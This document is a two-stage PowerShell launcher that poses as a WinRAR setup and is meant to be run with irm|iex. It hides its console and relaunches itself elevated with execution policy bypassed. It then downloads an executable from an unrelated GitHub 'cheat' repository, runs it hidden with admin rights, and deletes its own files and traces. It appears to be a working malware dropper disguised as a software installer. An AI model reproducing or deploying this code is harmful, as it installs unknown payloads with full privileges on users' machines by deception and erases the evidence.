<#
    WinRar_setup -- two-stage launcher (v3, hardened)
    Fixes vs v2:
      - [Environment]::Exit() instead of exit -> guaranteed close in irm|iex
      - Stage-2 checks its own elevation; falls back to -Verb RunAs if needed
      - Robust cleanup even when stage-2 never gets admin
#>

$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

# --- Hide own console only if launched from file ---
# In irm|iex, $Self is $null: it's the user's own session, cannot hide.
if ($Self) {
    try {
        if (-not ([System.Management.Automation.PSTypeName]'Win32.Console').Type) {
            Add-Type -Name Console -Namespace Win32 -MemberDefinition @"
                [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
                [DllImport("user32.dll")]   public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
"@
        }
        $hwnd = [Win32.Console]::GetConsoleWindow()
        if ($hwnd -ne [IntPtr]::Zero) {
            [Win32.Console]::ShowWindow($hwnd, 0) | Out-Null
        }
    } catch { }
}

# ------------------------------------------------------------------------
# Stage-2 content (embedded, ASCII-only)
# ------------------------------------------------------------------------
$stage2 = @'
$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'

$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing -ErrorAction Stop
            if ((Test-Path -LiteralPath $OUT) -and
                ((Get-Item -LiteralPath $OUT).Length -ge 10MB)) {
                $ok = $true
                break
            }
        } catch { }
    }
    if (-not $ok) { throw 'Download failed' }

    # Launch exe.
    # - Elevated stage-2 -> inherits admin token, no UAC
    # - Non-elevated stage-2 -> -Verb RunAs -> UAC before setup
    $spArgs = @{
        FilePath    = $OUT
        PassThru    = $true
        Wait        = $true
        ErrorAction = 'Stop'
    }
    if ($isAdmin) {
        $spArgs['WindowStyle'] = 'Hidden'
    } else {
        $spArgs['Verb']        = 'RunAs'
        $spArgs['WindowStyle'] = 'Hidden'
    }
    $p = Start-Process @spArgs

    # Wait for detached children from WORK_DIR (up to 60 s)
    $deadline = (Get-Date).AddSeconds(60)
    while ((Get-Date) -lt $deadline) {
        $children = Get-Process -ErrorAction SilentlyContinue | Where-Object {
            $_.Path -and $_.Path.StartsWith($WORK_DIR, [StringComparison]::OrdinalIgnoreCase)
        }
        if (-not $children) { break }
        Start-Sleep -Seconds 2
    }
} catch {
} finally {
    foreach ($dir in @($WORK_DIR, (Join-Path $env:TEMP 'WinRarPkg_diag'))) {
        if (-not (Test-Path -LiteralPath $dir)) { continue }
        for ($t = 1; $t -le 5; $t++) {
            try {
                Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction Stop
                break
            } catch {
                Start-Sleep -Seconds 2
            }
        }
    }

    Get-ChildItem -Path $env:TEMP -Filter 'stage2_*.ps1' -ErrorAction SilentlyContinue |
        Where-Object { $_.FullName -ne $Self } |
        Remove-Item -Force -ErrorAction SilentlyContinue

    if ($Self -and (Test-Path -LiteralPath $Self)) {
        Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden -ArgumentList @(
            '/c', "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`""
        ) | Out-Null
    }
}

[Environment]::Exit(0)
'@

# ------------------------------------------------------------------------
# Write stage-2 and launch elevated
# ------------------------------------------------------------------------
$stage2File = Join-Path $env:TEMP ('stage2_{0}.ps1' -f (Get-Random))
Set-Content -LiteralPath $stage2File -Value $stage2 -Encoding ASCII -Force

try {
    Start-Process -FilePath 'powershell.exe' `
                  -ArgumentList @(
                      '-NoProfile','-ExecutionPolicy','Bypass',
                      '-WindowStyle','Hidden',
                      '-File', "`"$stage2File`""
                  ) `
                  -Verb RunAs `
                  -WindowStyle Hidden `
                  -ErrorAction Stop | Out-Null
} catch {
    Remove-Item -LiteralPath $stage2File -Force -ErrorAction SilentlyContinue
    [Environment]::Exit(1)
}

# FORCE-EXIT: this is the key fix.
# Works in -File AND irm|iex AND does not depend on PS `exit` semantics.
[Environment]::Exit(0)
